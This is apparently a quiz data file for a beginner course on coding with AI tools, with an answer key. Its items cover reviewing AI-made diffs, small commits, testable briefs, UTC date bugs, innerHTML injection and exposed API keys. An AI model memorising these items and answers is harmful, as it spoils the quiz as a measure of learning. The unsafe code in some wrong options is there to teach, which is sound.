    {id:"t2u13-q02", lesson:"t2u13-l1", level:1, q:"What stays your job when an AI tool writes the code?", options:[
        {t:"Typing each line again by hand", why:"You can leave the typing to the tool."},
        {t:"Remembering the exact spelling of every function in the language", why:"You can look up the name of a function. It’s more important that you can judge the result."},
        {t:"Deciding what the app must do, and whether a change is good", ok:true, why:"The people who use the app need someone who answers for it. You can do that, and the tool can’t."},
        {t:"Making the tool feel responsible for its mistakes", why:"A tool has no feelings and can’t be responsible. The person who keeps the code is."}
      ]},
    {id:"t2u13-q03", lesson:"t2u13-l1", level:2, q:"Your new app has a text box for notes. You type `<i>milk</i>`, and the list shows *milk* in slanted letters. What does this show?", options:[
        {t:"The note was too short, so the browser changed its style", why:"The length of the note doesn’t matter. The `<i>` tag changed the style."},
        {t:"The app reads typed text as HTML, so it needs a fix", ok:true, why:"You should see the tag as you typed it. If the app reads it as HTML, typed code could run here too."},
        {t:"The app has a useful extra: people can style their notes", why:"Nobody asked for this, and it lets anyone’s text act as code on the page."},
        {t:"The style sheet has a rule for slanted text in lists", why:"A style rule would change every note, not only the one with a tag."}
      ]},
    {id:"t2u13-q04", lesson:"t2u13-l1", level:2, q:"Which line is safe for showing a name that a person typed?", options:[
        {t:"`item.innerHTML = name;`", why:"`innerHTML` reads the name as HTML, so any tags in it take effect."},
        {t:"`item.innerHTML = \"<b>\" + name + \"</b>\";`", why:"The name still goes through `innerHTML`, and the bold tags around it don’t change that."},
        {t:"`item.innerHTML = name.trim();`", why:"`trim` only removes the spaces at both ends. Any tags in the name are still there."},
        {t:"`item.textContent = name;`", ok:true, why:"`textContent` shows the characters as they are, so tags in a name do nothing."}
      ]},
    {id:"t2u13-q05", lesson:"t2u13-l1", level:3, q:"An assistant answers: “Done. Everything works.” You try two ordinary names, and both appear. What is the best next step?", options:[
        {t:"Keep the code, because the message and the test agree", why:"The message is only a claim, and you tested two ordinary names. You still don’t know what happens with unusual ones."},
        {t:"Ask the assistant whether it is sure that everything works", why:"If the assistant says “yes” again, you have more text, but you still haven’t tested anything."},
        {t:"Try names that could break it, then read the code", ok:true, why:"Two easy names can’t show you much. You learn more from unusual input and from the code itself."},
        {t:"Throw the code away and write the page by hand", why:"You have no reason to throw the code away yet. Find out first what’s right and what’s wrong."}
      ]},
    {id:"t2u13-q06", lesson:"t2u13-l1", level:3, q:"You used an AI tool for a script, read each line, tested it and can explain it. A friend says, “So you vibe-coded it.” What is the fairest reply?", options:[
        {t:"“Yes. Any code that comes from an AI tool is vibe coding.”", why:"“Vibe coding” means that you don’t read the code, and you read all of it."},
        {t:"“No. I reviewed it, tested it, and I can explain it.”", ok:true, why:"You reviewed the code, tested it and can explain it. A vibe coder doesn’t do these three things."},
        {t:"“Yes, but only because I didn’t type the code myself.”", why:"It doesn’t matter here who typed the code. It matters who checked it."},
        {t:"“No. The tool ran without errors, so it’s real programming.”", why:"Vibe-coded apps can run without errors too. The difference is that you read and tested the code."}
      ]},
    {id:"t2u13-q07", lesson:"t2u13-l2", level:1, q:"What is the job of the “must never do” part of a brief?", options:[
        {t:"To list features that can wait until version 2", why:"Features that can wait go in a “not now” list. They’re good ideas for later."},
        {t:"To say what would harm people or break a promise", ok:true, why:"It’s never all right to harm people or break a promise, so these lines stay true for every step of the project."},
        {t:"To warn the tool about mistakes it made last time", why:"This part is about the app, not about the tool. Past mistakes may still give you ideas for it."},
        {t:"To describe screens that nobody liked in earlier versions", why:"Screens that nobody liked are a matter of taste. This part of the brief sets limits."}
      ]},
    {id:"t2u13-q08", lesson:"t2u13-l2", level:1, q:"Why is a small example with dates useful in the brief?", options:[
        {t:"It makes the brief look more complete to other people", why:"It doesn’t matter how complete the brief looks. The example is there for another reason."},
        {t:"It gives the tool some real data that it can store", why:"The example is made up. Keep real data out of the brief."},
        {t:"It shows one exact case that you can test later", ok:true, why:"“Due December 24, looked at on December 25” has only one right answer, so you can test it."},
        {t:"It tells the tool which year and calendar it should use", why:"The example may help a little with that, but this isn’t the main reason."}
      ]},
    {id:"t2u13-q09", lesson:"t2u13-l2", level:2, q:"A brief says: “It should be easy to use.” How can you make this line testable?", options:[
        {t:"“It should be very easy to use for all kinds of people.”", why:"The line is longer now, but still nobody can check it."},
        {t:"“It should look modern, clean and friendly on every screen.”", why:"“Modern”, “clean” and “friendly” mean different things to different people."},
        {t:"“It should be as easy to use as the most popular apps.”", why:"The line doesn’t say which apps are meant, or which part of them, so you can’t test it."},
        {t:"“Every field has a label, and Tab reaches every button.”", ok:true, why:"You can open the page and check the labels and the Tab key yourself."}
      ]},
    {id:"t2u13-q10", lesson:"t2u13-l2", level:2, q:"A brief for an AI tool has a part called “How we work”. Which line belongs there?", options:[
        {t:"“Change only what the step needs, and list every file you changed.”", ok:true, why:"This line tells the tool how to work with you, so it’s true for every step."},
        {t:"“A borrowed tool is overdue from the day after its due date.”", why:"The line is a rule of the app, so it goes under “What it does”."},
        {t:"“The app is for one person who shares tools with eight neighbors.”", why:"This line describes the person who uses the app, so it goes under “Who it is for”."},
        {t:"“Never send the list to another address.”", why:"Here you set a limit for the app, so the line goes under “What it must never do”."}
      ]},
    {id:"t2u13-q11", lesson:"t2u13-l2", level:3, q:"Your brief has no word about deleting. The finished app deletes a recipe at one tap, without a question. What is the best conclusion?", options:[
        {t:"The tool made a clear mistake, so the brief can stay the same", why:"The brief didn’t say anything about deleting, so the tool chose for itself. Without a rule, it can do the same again."},
        {t:"The brief had a gap, so add a rule and ask for the change", ok:true, why:"Add one line, such as “Ask before deleting”. It covers this step and all later ones."},
        {t:"The brief was too long, so the tool lost the important part", why:"The brief had no rule about deleting, so its length isn’t the reason."},
        {t:"Every brief needs a rule for each thing that could happen", why:"Nobody can write a rule for everything. You add a rule when you find out that something matters."}
      ]},
    {id:"t2u13-q12", lesson:"t2u13-l2", level:3, q:"Two briefs for a study timer. A: “Make a beautiful timer app.” B: “One timer for one student. It counts down 25 minutes and plays a sound. Nothing is sent anywhere.” What can B do that A can’t?", options:[
        {t:"B makes sure that the code will have no mistakes", why:"No brief can promise that. You still have to read the code and test it."},
        {t:"B lets the student use the app before the code is finished", why:"A brief is only a plan. The student can’t use it as an app."},
        {t:"B gives the reader three facts to check in the result", ok:true, why:"With brief B, you can check the 25 minutes, the sound and that nothing is sent."},
        {t:"B lets the tool choose the best features for the student", why:"In B, the person has already chosen the features, so the tool has less to choose."}
      ]},
    {id:"t2u13-q13", lesson:"t2u13-l3", level:1, q:"What is a “last good version”?", options:[
        {t:"The newest version that the AI tool has sent you", why:"The newest version may be the one with the mistake."},
        {t:"The version with the most features in it so far", why:"A version can have many features, and some of them may not work."},
        {t:"The last saved version that passed all your checks", ok:true, why:"This version passed all your checks, so you can always go back to it."},
        {t:"The first version, before the tool changed anything", why:"The first version was empty or very small, and you’ve come further since then."}
      ]},
    {id:"t2u13-q14", lesson:"t2u13-l3", level:1, q:"What makes a step small enough?", options:[
        {t:"You can read, test and undo it by itself", ok:true, why:"You need to be able to do all three. If one of them is hard, make the step smaller."},
        {t:"It changes one file and no more than ten lines", why:"Some good steps change several files, so counting files or lines isn’t the way to decide."},
        {t:"The tool can finish it in less than one minute", why:"It doesn’t matter how fast the tool writes. You need enough time to read the change."},
        {t:"It adds a feature that people can see on the screen", why:"You can’t see every good step on the screen. Adding tests is one example."}
      ]},
    {id:"t2u13-q15", lesson:"t2u13-l3", level:2, q:"Your last commit works. A new answer from the tool changed three files and broke the page. Nothing is committed yet. What brings the three files back?", options:[
        {t:"`git add .`", why:"`git add .` would get the broken files ready for the next commit."},
        {t:"`git restore .`", ok:true, why:"`git restore .` puts changed files back to the last saved state, so the new edits are gone."},
        {t:"`git log`", why:"`git log` only shows you the list of commits."},
        {t:"`git push`", why:"`git push` sends your commits to GitHub. It doesn’t bring anything back."}
      ]},
    {id:"t2u13-q16", lesson:"t2u13-l3", level:2, q:"Which request is one good step for a recipe box?", options:[
        {t:"“Add search, categories and photos, and make it look better.”", why:"This request has four steps in it. If one of them has a mistake, it’s hard to see behind the others."},
        {t:"“Improve the app in the way that you think is best.”", why:"The tool would choose the goal for you, and you couldn’t say when the step is done."},
        {t:"“Finish everything in the brief that is still missing.”", why:"Everything that is missing could be half the app, and that’s too much for one step."},
        {t:"“Add a search field above the list. When nothing matches, say so.”", ok:true, why:"You ask for one feature here, and you can tell when it’s finished."}
      ]},
    {id:"t2u13-q17", lesson:"t2u13-l3", level:3, q:"You accept three steps without testing. Then the app fails. Each step is a separate commit. What helps most now?", options:[
        {t:"Going back one commit at a time until the app works", ok:true, why:"When you find the last commit that works, you know that the next one contains the mistake."},
        {t:"Asking the tool to rewrite the whole app from the brief", why:"You’d throw away the good parts, and you’d have to check a lot of new code."},
        {t:"Reading all the code of the app from the first line", why:"You’d find the mistake in the end, but the commits point to a much smaller place."},
        {t:"Adding a fourth step that repairs the first three", why:"You don’t know yet what needs repairing, so find the step with the mistake first."}
      ]},
    {id:"t2u13-q18", lesson:"t2u13-l3", level:3, q:"A tool answers one request with 600 new lines. They seem to work. What is the most sensible reaction?", options:[
        {t:"Accept them, since a large change that works saves many steps", why:"After a quick look, you can’t know that all 600 lines work."},
        {t:"Read the first 100 lines, and trust the rest if they are good", why:"The first 100 lines may be fine, and the mistake may be in line 450."},
        {t:"Go back, and ask for the first part only", ok:true, why:"You can read and test a smaller piece with care."},
        {t:"Ask the tool to describe the 600 lines in a few sentences", why:"A description isn’t the same as the code, and it may leave out something important."}
      ]},
    {id:"t2u13-q19", lesson:"t2u13-l4", level:1, q:"In a diff, what does a line that starts with `-` mean?", options:[
        {t:"It is a mistake that needs a repair", why:"A diff doesn’t judge the code. It only shows what changed."},
        {t:"It was in the old version and is gone now", ok:true, why:"Lines in red or with a minus show what the change took away."},
        {t:"It will be added in the next version", why:"In a diff, added lines start with `+`."},
        {t:"It is a comment that the browser ignores", why:"The minus sign belongs to the diff. You won’t find it in the code itself."}
      ]},
    {id:"t2u13-q20", lesson:"t2u13-l4", level:1, q:"Which files should you look at first after an AI change?", options:[
        {t:"The files with the most new lines in them", why:"Long files take more time to read, but a short change can matter more."},
        {t:"The files that you wrote by yourself", why:"It doesn’t matter who wrote a file. That doesn’t show you where the risk is."},
        {t:"The files in alphabetical order, as Git lists them", why:"Git sorts the names by the alphabet, and that tells you nothing about risk."},
        {t:"The files you didn’t expect in the list", ok:true, why:"If a file surprises you, something may be wrong there, and you only had to read a list to notice."}
      ]},
    {id:"t2u13-q21", lesson:"t2u13-l4", level:2, q:"You asked for a dark color theme. The list of changed files is `style.css`, `index.html` and `rules.js`. Which question comes first?", options:[
        {t:"Why did a color change touch `rules.js`?", ok:true, why:"The date rules have nothing to do with colors, so read that change first."},
        {t:"Why did `style.css` change and not a new file?", why:"Colors belong in the style sheet, so you’d expect `style.css` to change."},
        {t:"Is the dark theme as beautiful as you hoped?", why:"You can look at the design later. Make sure first that nothing else is broken."},
        {t:"Did the tool use the newest way to write colors?", why:"How the colors are written is a small matter next to a change in the rules."}
      ]},
    {id:"t2u13-q22", lesson:"t2u13-l4", level:2, q:"The tool’s message says “All 20 tests pass”. The diff shows that one old test has a new expected answer. What do you do?", options:[
        {t:"Accept it. The tests pass, so the new answer must be right", why:"The tests may pass only because someone changed the expected answer to fit the code."},
        {t:"Delete the test, because it was wrong before", why:"You don’t know that the test was wrong. It may be the only test that noticed the mistake."},
        {t:"Compare the new answer with the brief", ok:true, why:"The brief says what’s right, so you can find out whether the code or the test is wrong."},
        {t:"Run the tests a second time to be sure", why:"The tests will pass again, but you still won’t know if they check the right thing."}
      ]},
    {id:"t2u13-q23", lesson:"t2u13-l4", level:3, q:"A step adds a “Share” button that nobody asked for. It works well. What is the most careful decision?", options:[
        {t:"Keep it, because a free feature that works is a gift", why:"The button isn’t really free. You’d have to read, test and repair it for as long as the app exists."},
        {t:"Keep it, but hide the button with a style rule", why:"The button’s code would stay in your app, and nobody would look at it anymore."},
        {t:"Ask for a better version of the button", why:"You didn’t plan this feature, and now you’d spend even more time on it."},
        {t:"Ask for its removal, and note the idea for later", ok:true, why:"The step stays small this way. If the idea is good, it can become its own step later."}
      ]},
    {id:"t2u13-q24", lesson:"t2u13-l4", level:3, q:"An answer has 90 changed lines. You understand 80 of them. The app works. Which reason is the best one for not keeping it yet?", options:[
        {t:"A change with more than 50 lines is always too long", why:"There’s no fixed limit of 50 lines. Ask yourself whether you can judge the change."},
        {t:"The ten lines may do something you would refuse", ok:true, why:"You can’t decide about lines that you don’t understand. Ask the tool, or look the names up."},
        {t:"The tool may take the change back tomorrow", why:"The files are on your computer, and nothing changes them by itself."},
        {t:"Someone may ask you to write the ten lines by hand", why:"Maybe nobody will ever ask you. The risk is in the app, and it’s there today."}
      ]},
    {id:"t2u13-q25", lesson:"t2u13-l5", level:1, q:"What is a feature list used for after each change?", options:[
        {t:"To plan which features the next version of the app will need", why:"A list like that would be a plan. This one is about what the app already does."},
        {t:"To check that everything that worked before still works", ok:true, why:"After each change, you go through the whole list, not only the new part."},
        {t:"To show new people what they can do with the app", why:"An introduction for new people belongs in the README. The feature list is for you."},
        {t:"To tell the AI tool what it did wrong last time", why:"The list shows what the app can do. It isn’t a report about a mistake."}
      ]},
    {id:"t2u13-q26", lesson:"t2u13-l5", level:1, q:"Your tests all pass. Why would you change `<` to `>` in your date rule for a moment, on purpose?", options:[
        {t:"To see if the tests can fail", ok:true, why:"If a test can’t fail, it tells you nothing. Change the sign back when you’ve seen the result."},
        {t:"To repair a mistake in the date rule", why:"The date rule was right before. You make it wrong on purpose, only for a moment."},
        {t:"To make the tests run faster", why:"The tests run just as fast with either sign."},
        {t:"To sort the list in the other direction", why:"This line decides what is overdue. It doesn’t sort the list."}
      ]},
    {id:"t2u13-q27", lesson:"t2u13-l5", level:2, q:"In JavaScript, `new Date(\"2026-07-01\")` runs on a phone in Mexico City (UTC−6). Which moment does it create, in local time?", options:[
        {t:"July 1, midnight", why:"You’d get that with `new Date(2026, 6, 1)`, which uses the local time zone."},
        {t:"July 1, 6 in the morning", why:"You added the six hours. West of UTC, they go in the other direction."},
        {t:"July 1, at the current time", why:"The text doesn’t give a time, so JavaScript uses midnight and not the time now."},
        {t:"June 30, 6 in the evening", ok:true, why:"The text is read as midnight in UTC. The clock in Mexico City is six hours behind, so it’s still June 30 there."}
      ]},
    {id:"t2u13-q28", lesson:"t2u13-l5", level:2, q:"Your habit tracker works in every test. Then a friend taps **Done** twice, quickly, and the day counts double. What does this show?", options:[
        {t:"The friend used the app in a wrong way", why:"People often tap twice, so the app should expect it."},
        {t:"The tests were too old and had to be run again", why:"If you run the same tests again, you’ll get the same result. None of them covers this case."},
        {t:"Your tests covered only careful use", ok:true, why:"You knew where to tap and how often, but a stranger doesn’t. Your tests need cases like this too."},
        {t:"Counting habits isn’t possible without a server", why:"An app can count habits without a server. It needs a rule: one mark per habit and day."}
      ]},
    {id:"t2u13-q29", lesson:"t2u13-l5", level:3, q:"All tests pass, and the new feature works. You still open an old backup file, try an older feature and reload the page. Why?", options:[
        {t:"A change can break something that no test covers", ok:true, why:"A change can remove a button, for example, while all the tests still pass."},
        {t:"Passing tests usually mean that the tests are wrong", why:"Tests that pass are usually right, but they only check what someone wrote down."},
        {t:"Tests lose their value after they have passed once", why:"You can use the same tests again after every later change."},
        {t:"Reloading the page makes the tests more exact", why:"Reloading the page has no effect on how exact the tests are."}
      ]},
    {id:"t2u13-q30", lesson:"t2u13-l5", level:3, q:"A packing app says “Trip starts tomorrow” one day too early, but only for users in Brazil and Canada. What is the most likely cause?", options:[
        {t:"The app needs a translation for these countries", why:"The sentence is in the right language, but it appears on the wrong day."},
        {t:"The phones there are set to the wrong date", why:"It’s unlikely that the phones in two countries all have the same mistake."},
        {t:"The date text is read as midnight in UTC", ok:true, why:"Brazil and Canada are west of UTC. At midnight in UTC, it’s still the day before there."},
        {t:"The list of trips is sorted in the wrong order", why:"Sorting only changes the order of the trips. It doesn’t change a date."}
      ]},
    {id:"t2u13-q31", lesson:"t2u13-l6", level:1, q:"Why can’t the JavaScript of a public page keep a secret?", options:[
        {t:"JavaScript files are too short to hide anything in", why:"The length of the file makes no difference. Think about who gets the file."},
        {t:"The browser downloads the file, so anyone can read it", ok:true, why:"Every visitor’s device gets a full copy of the code."},
        {t:"AI tools always print secrets on the page", why:"The page may never show the secret, but people can still read it in the file."},
        {t:"Search engines refuse to show pages with secrets", why:"Search engines don’t check pages for secrets, and it wouldn’t protect you if they did."}
      ]},
    {id:"t2u13-q32", lesson:"t2u13-l6", level:1, q:"Which of these apps should you not build without help from someone with more experience?", options:[
        {t:"A packing list that is saved in one browser", why:"You’ve learned enough to build and check a list like this."},
        {t:"A study timer that plays a sound", why:"A study timer doesn’t handle any private data, so you can build it."},
        {t:"A club page where members pay their yearly fee", ok:true, why:"This page needs accounts and payments, so you need someone who knows how to make them safe."},
        {t:"A list of books that you own, with a backup file", why:"A book list for yourself is a simple app. It needs no accounts and no payments."}
      ]},
    {id:"t2u13-q33", lesson:"t2u13-l6", level:2, q:"You want to know if an app contacts other addresses. Which search in the code is the best start?", options:[
        {t:"`innerHTML`", why:"With `innerHTML`, you find places with unsafe text, not contact with other addresses."},
        {t:"`localStorage`", why:"This search finds the places where the app saves data on the device."},
        {t:"`function`", why:"You’d find nearly every part of the script this way."},
        {t:"`http`", ok:true, why:"When an app contacts another address, the code usually has the full address, and it starts with `http`."}
      ]},
    {id:"t2u13-q34", lesson:"t2u13-l6", level:2, q:"You want help with an app for a sports club. The mistake appears only with the real member list. What should go into the AI tool?", options:[
        {t:"A made-up list with the same odd cases", ok:true, why:"The tool can see the problem in the made-up list, and no member’s data leaves the club."},
        {t:"The real list, with a request to keep it private", why:"Asking the tool doesn’t protect the list. The data has already left your computer."},
        {t:"The real list without the first names", why:"You can still tell who people are from their last names, addresses or birthdays."},
        {t:"Only a sentence that says the app has a mistake", why:"This is safe, but it doesn’t give the tool enough to find the mistake."}
      ]},
    {id:"t2u13-q35", lesson:"t2u13-l6", level:3, q:"An AI tool adds this to a small shop page: `const KEY = \"sk-…\"; // needed for payments`. It works. What is the right decision?", options:[
        {t:"Keep it, but move the line to the end of the file", why:"Visitors can read the end of the file too."},
        {t:"Keep it, and ask visitors not to look at the code", why:"People who are looking for keys won’t care about your request."},
        {t:"Take it out, cancel the key, and get help with payments", ok:true, why:"Someone may have seen the key already, so cancel it. Payments need an expert."},
        {t:"Give the constant a name that nobody will notice", why:"Some programs search pages for text that looks like a key. They don’t need the name."}
      ]},
    {id:"t2u13-q36", lesson:"t2u13-l6", level:3, q:"Your habit tracker is only for you. A friend asks for a version in which a whole clinic can log symptoms. What changes most?", options:[
        {t:"The design: a clinic needs a more serious look", why:"A clinic may want another look, but that’s the smallest part of the change."},
        {t:"The risk: other people’s health data needs expert care", ok:true, why:"A mistake could now harm many people, and there are laws about health data."},
        {t:"The language: medical words need a dictionary", why:"You can look up medical words, so they aren’t the real danger."},
        {t:"The size: more entries need a longer list", why:"Making the list longer is easy. It’s much harder to protect what’s in it."}
      ]},
    {id:"t2u13-q37", lesson:"t2u13-l7", level:1, q:"What does it mean when an AI tool “goes in circles”?", options:[
        {t:"It writes a loop in the code that never ends", why:"You’re thinking of an endless loop in a program. Here, the conversation repeats itself."},
        {t:"It offers new versions of an idea that has already failed", ok:true, why:"Each answer sounds new, but the tool still hasn’t found the cause."},
        {t:"It asks you the same question many times in one conversation", why:"The same question again and again would be annoying, but it’s a different problem."},
        {t:"It returns to the last good version by itself", why:"A tool that went back by itself would be helpful, but you have to do this yourself."}
      ]},
    {id:"t2u13-q38", lesson:"t2u13-l7", level:1, q:"After two failed fixes, what should you do first?", options:[
        {t:"Ask for a third fix, with a stronger warning", why:"A stronger warning doesn’t tell the tool anything new about the cause."},
        {t:"Keep both fixes, because one of them may help later", why:"If you keep fixes that failed, the code gets harder to read."},
        {t:"Stop, and go back to the last good version", ok:true, why:"From there, you can look for the cause in code that you know."},
        {t:"Delete the feature that shows the problem", why:"You may have to delete the feature in the end, but try other things first."}
      ]},
    {id:"t2u13-q39", lesson:"t2u13-l7", level:2, q:"Your chat about one mistake has 30 messages, with three wrong ideas in it. What gives the next request the best chance?", options:[
        {t:"A new conversation with the brief, the code and the cause", ok:true, why:"In a new conversation, the tool doesn’t see the three wrong ideas anymore."},
        {t:"A long message that answers all 30 earlier ones", why:"The conversation would get even longer, and the wrong ideas would still be in it."},
        {t:"The same request again, a few minutes later", why:"The tool would get the same text again, with no new information."},
        {t:"A message that says how much time has been lost", why:"It’s easy to understand why you’d write this, but it doesn’t help to find the cause."}
      ]},
    {id:"t2u13-q40", lesson:"t2u13-l7", level:2, q:"Which sentence describes a cause, and not only a symptom?", options:[
        {t:"“The timer shows a strange number after the break.”", why:"This sentence tells you what someone sees, but not why it happens."},
        {t:"“The timer is still wrong, even after the second fix.”", why:"This sentence only reports the symptom a second time. You still don’t learn why it happens."},
        {t:"“The timer never works when I need it most, and I am tired of it.”", why:"The sentence tells you how the person feels about the symptom."},
        {t:"“The timer starts again without setting `seconds` to 0.”", ok:true, why:"This sentence names the place in the code that leads to the wrong number."}
      ]},
    {id:"t2u13-q41", lesson:"t2u13-l7", level:3, q:"You added `setTimeout` to repair a focus problem. Now the code waits 100 milliseconds, and the problem is still there. What does this result tell you?", options:[
        {t:"The wait is too short, so 500 milliseconds should work", why:"If the button is gone after 100 milliseconds, it’s still gone after 500."},
        {t:"Time isn’t the cause, so the idea behind the fix is wrong", ok:true, why:"The failed fix has taught you something: the wait isn’t the answer. Now look somewhere else."},
        {t:"The browser is too old to know `setTimeout`", why:"Every browser in use knows `setTimeout`. If one didn’t, you’d see an error."},
        {t:"The focus can’t be moved with JavaScript at all", why:"JavaScript can move the focus with `focus()`, if the element is on the page."}
      ]},
    {id:"t2u13-q42", lesson:"t2u13-l7", level:3, q:"You have found the cause of a mistake yourself. The repair is one line. What is the most sensible way to make it?", options:[
        {t:"Write the line yourself, or ask for exactly this change", ok:true, why:"You know the cause, so both ways are quick and easy to check."},
        {t:"Ask the tool to find the cause again, to compare", why:"You’ve already found the cause, and a new search could lead you away from it."},
        {t:"Ask for a new version of the whole file, with the repair in it", why:"You need to change one line, but you’d get hundreds of lines to check."},
        {t:"Leave the mistake, because it is only one line", why:"Even if the repair is only one line, the mistake can still cause a lot of trouble."}
      ]},
    {id:"t2u13-q43", lesson:"t2u13-l8", level:1, q:"What is a fair way to compare how long two versions took?", options:[
        {t:"Count only the time until the first version appeared", why:"You’d leave out the time for reading, testing and repairing."},
        {t:"Count everything until the version passed all checks", ok:true, why:"When a version has passed all the checks, people can use it, so stop the clock there."},
        {t:"Count the lines of code, and divide by the hours", why:"More lines don’t make an app better. The shorter version may be the better one."},
        {t:"Ask yourself which version felt faster to make", why:"Studies have shown that people can be wrong about how fast they were."}
      ]},
    {id:"t2u13-q44", lesson:"t2u13-l8", level:1, q:"What does an honest note about AI help contain?", options:[
        {t:"What the tool did, and what you checked yourself", ok:true, why:"From these two facts, readers learn how the work was made and who answers for it."},
        {t:"The name of the tool, printed as large as your own", why:"The name of the tool doesn’t tell readers what it did or what you checked."},
        {t:"An apology for having used a tool at all", why:"If the rules allow the tool, you don’t need to be sorry for using it."},
        {t:"Every message that you sent to the tool", why:"Nobody needs to read all your messages. A few sentences are enough."}
      ]},
    {id:"t2u13-q45", lesson:"t2u13-l8", level:2, q:"The AI version of our example app stays open overnight. The next morning, the ladder is one day late, but the list doesn’t say “Overdue”. Why?", options:[
        {t:"The date rule in `isOverdue` is wrong again", why:"The rule is right, and its tests pass. The app just didn’t use it again."},
        {t:"The saved list was lost during the night", why:"The ladder and the borrower are still on the list, so the data wasn’t lost."},
        {t:"The phone changed its time zone overnight", why:"The story doesn’t mention another time zone, and you can explain the problem without one."},
        {t:"The app worked out “today” when it last drew the list", ok:true, why:"The app draws the list again only when someone changes or searches something, so it still uses yesterday’s date."}
      ]},
    {id:"t2u13-q46", lesson:"t2u13-l8", level:2, q:"You can use the code of an app, but you can’t say what four of its lines do. What is the best plan before you publish it?", options:[
        {t:"Publish it now, and look at the four lines if people complain", why:"People may never notice what the four lines do, so they can’t complain. That’s the danger."},
        {t:"Hide the four lines in a separate file, away from the rest", why:"The four lines would still run, and now they’d be harder to find too."},
        {t:"Learn what they do, or replace them with code you know", ok:true, why:"After that, you can explain every line of your app and answer for it."},
        {t:"Write in the README that the tool made these four lines", why:"It’s good to be open about this, but you still don’t know what the lines do."}
      ]},
    {id:"t2u13-q47", lesson:"t2u13-l8", level:3, q:"Two people build the same timer. Person A writes it by hand in 6 hours and can explain all of it. Person B directs a tool, needs 3 hours and can explain about half. Who did better?", options:[
        {t:"A, because work by hand is always worth more", why:"If the goal was to have a timer by tonight, B’s way was a good choice."},
        {t:"B, because half the time means twice the result", why:"The time doesn’t tell you what B will be able to repair next month."},
        {t:"Neither, because a timer is too small to compare", why:"Small projects are good for a comparison, because you can see everything in them."},
        {t:"It depends on whether they wanted a tool or a skill", ok:true, why:"A learned more, and B was faster. But B still has code to read."}
      ]},
    {id:"t2u13-q48", lesson:"t2u13-l8", level:3, q:"A study finds that developers who used an AI assistant scored lower on a quiz about a new library. What can you fairly conclude?", options:[
        {t:"Using AI tools makes programmers worse at their job", why:"The study looked at one quiz after one task, not at whole careers."},
        {t:"In that task, using AI came with learning less", ok:true, why:"This conclusion stays close to what the study measured."},
        {t:"The people with the AI assistant were less talented", why:"People were put in the groups at random, so this isn’t likely."},
        {t:"Nobody should use an AI tool while learning to code", why:"In the same study, people who asked the AI for explanations had better results."}
      ]}
  ]
});
